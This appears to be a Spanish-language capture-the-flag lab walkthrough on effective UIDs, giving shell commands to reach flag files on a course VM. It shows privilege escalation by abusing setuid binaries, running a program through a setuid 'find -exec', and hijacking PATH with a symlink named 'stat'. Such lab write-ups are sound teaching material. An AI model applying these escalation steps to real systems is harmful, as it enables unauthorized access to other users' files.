# B2 - Effective UID

En GitHub, cada bloque tiene un botón de copiar arriba a la derecha.
En la terminal de Kali pegá con **Ctrl+Shift+V** y apretá Enter.

> Todo esto necesita la VM levantada (`10.168.192.7`). No hay nada precalculable offline.

---

## 1. Read

```bash
chmod 0600 alice_ecdsa
ssh -p 2257 -i alice_ecdsa alice@10.168.192.7

find / -user eve 2>/dev/null
# /usr/bin/evehelper
stat /usr/bin/evehelper
/usr/bin/evehelper alice_flag
```

---

## 2. SetUID

```bash
find / -user bob 2>/dev/null
stat /usr/sbin/show-local
# Access: (4755/-rwsr-xr-x)  Uid: (1001/bob)
/usr/sbin/show-local bob_flag
```

---

## 3. Exec

Necesitamos correr `./reveal_darleen_flag darleen_flag` con permisos de darleen:

```bash
find / -user darleen -type f -perm -u=s 2>/dev/null
# /usr/bin/find, /bin/tar

/usr/bin/find . -name "darleen_flag" -exec ./reveal_darleen_flag {} \;
```

---

## 4. Path Hacking

```bash
chmod 0600 alice_ecdsa
ssh -p 2257 -i alice_ecdsa alice@10.168.192.7

find / -user charlie -type f -perm -u=s 2>/dev/null
# /home/charlie/my_stat

vi /home/charlie/my_stat.c
# hace execlp("stat", ...) -> busca "stat" en el PATH

ln -s /home/alice/reveal_charlie_flag ./stat
PATH=.:$PATH /home/charlie/my_stat /home/alice/charlie_flag
```
